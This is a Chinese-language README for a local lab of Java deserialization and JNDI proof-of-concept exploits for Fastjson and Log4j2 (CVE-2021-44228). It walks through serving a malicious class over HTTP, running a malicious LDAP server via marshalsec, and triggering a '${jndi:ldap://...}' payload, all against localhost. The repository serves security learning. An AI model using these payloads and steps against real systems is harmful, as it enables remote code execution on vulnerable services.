## java-deserialization-lab

本仓库用于本地调试和学习常见的 Java 反序列化 / JNDI 相关漏洞 PoC。

目前包含三类实验工程：

- `fastjson-vul`：Fastjson 反序列化链本地 PoC（JdbcRowSetImpl + JNDI、TemplatesImpl 等）
- `apache-log4j-poc`：Log4j2 JNDI RCE（CVE-2021-44228）本地 PoC
- `java-deserialization-readobject-lab`：**原生 `ObjectInputStream.readObject` 机制**演示（与 JNDI Reference 链路对照，无 gadget）
- `vulhub-examples/`：与 [Vulhub](https://github.com/vulhub/vulhub) 目录结构对照的**独立学习工程**（见该目录下 `README.md`）。其中 `fastjson/1.2.24-rce/java-cc` 为 Commons Collections 链式调用与触发器演示代码。

> 仅供安全学习与自测使用，严禁在未授权环境中利用。

### 目录结构（当前本地）

- `fastjson-vul/`  
  Maven 工程，演示多条 Fastjson 利用链（默认 fastjson 1.2.47，可通过 Maven Profile 切换至 1.2.24 等版本）。

  关键 PoC（示例）：

  - `src/main/java/com/nk7/demo/PocJdbc124.java`  
    使用 `@type":"com.sun.rowset.JdbcRowSetImpl"` + JNDI（LDAP/RMI）触发 `JdbcRowSetImpl.connect()` 中的 `InitialContext.lookup`，配合 `exploit/TouchFile.java` 写标记文件。
  - `src/main/java/com/nk7/demo/templates/TemplatesPoc124.java`  
    使用 `TemplatesImpl` + `_bytecodes` 链，通过 Javassist 生成恶意字节码并在类初始化中执行。

- `apache-log4j-poc/`  
  演示 Log4j2 2.14.1 中 `${jndi:ldap://...}` 触发的 JNDI RCE：

  - `Log4J.java`：`logger.error("${jndi:ldap://127.0.0.1:7912/test}")` 为入口。
  - `LDAPRefServer.java`：使用 UnboundID 起恶意 LDAP，返回带 `javaCodeBase` / `javaFactory=Exploit` 的引用，指向 HTTP 上的 `Exploit.class`。
  - `Exploit.java`：在 `static {}` 中调用 `Runtime.getRuntime().exec("calc")` 作为 RCE 效果演示。

- `java-deserialization-readobject-lab/`  
  **非 Reference**：演示 `ObjectOutputStream` → 字节 → `ObjectInputStream.readObject()`，以及自定义 `readObject` 钩子；与「JNDI + Reference + HTTP `.class`」对照学习。运行：`cd java-deserialization-readobject-lab && mvn -q compile exec:java`。

### 环境要求（建议）

- JDK 8（推荐与实验中使用的一致，例如 `jdk1.8.0_102`）
- Maven 3.x
- Python 3（用于快速起 HTTP 靶服：`python -m http.server <port>`）

### 使用说明（概览）

#### 1. Fastjson PoC（`fastjson-vul`）

1. 在 `fastjson-vul` 根目录编译：

   ```bash
   mvn -q -Pfv-124 compile
   ```

2. 进入 vulhub `exploit` 目录（示例，实际路径视本地情况而定），起 HTTP / LDAP 服务，提供 `TouchFile.class`：

   - HTTP：`python -m http.server 8001`
   - LDAP（marshalsec）：`java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.LDAPRefServer "http://127.0.0.1:8001/#TouchFile" 1389`

3. 使用 JDK8 运行 `PocJdbc124`，构造 JSON payload 并触发 Fastjson 反序列化：

   ```bash
   java -cp "target/classes;[依赖CP]" com.nk7.demo.PocJdbc124
   ```

4. 在系统临时目录（例如 Windows 下 `%TEMP%`）检查 `fastjson-jndi-poc.txt` 是否生成，以确认 `TouchFile` 的 `static {}` 是否执行。

#### 2. Log4j2 PoC（`apache-log4j-poc`）

1. 在 `apache-log4j-poc/src/main/java` 起 HTTP 服务提供 `Exploit.class`：

   ```bash
   python -m http.server 80
   ```

2. 在 IDEA 或命令行中运行 `LDAPRefServer`，监听 `7912` 端口，并将 JNDI 引用指向 `http://127.0.0.1:80/#Exploit`。

3. 运行 `Log4J.main`，触发：

   ```java
   logger.error("${jndi:ldap://127.0.0.1:7912/test}");
   ```

4. 观察本机是否弹出计算器（或其它 Exploit 副作用），以及 LDAP 控制台是否打印：

   ```text
   Send LDAP reference result for test redirecting to http://127.0.0.1:80/Exploit.class
   ```

### 风险提示

- **务必仅在本地、隔离环境中运行本仓库示例代码。**
- 不要将这些 PoC 部署到生产环境或未授权的网络中。
- 推送到 GitHub 前，请确认不包含任何真实业务代码、密钥或敏感信息。

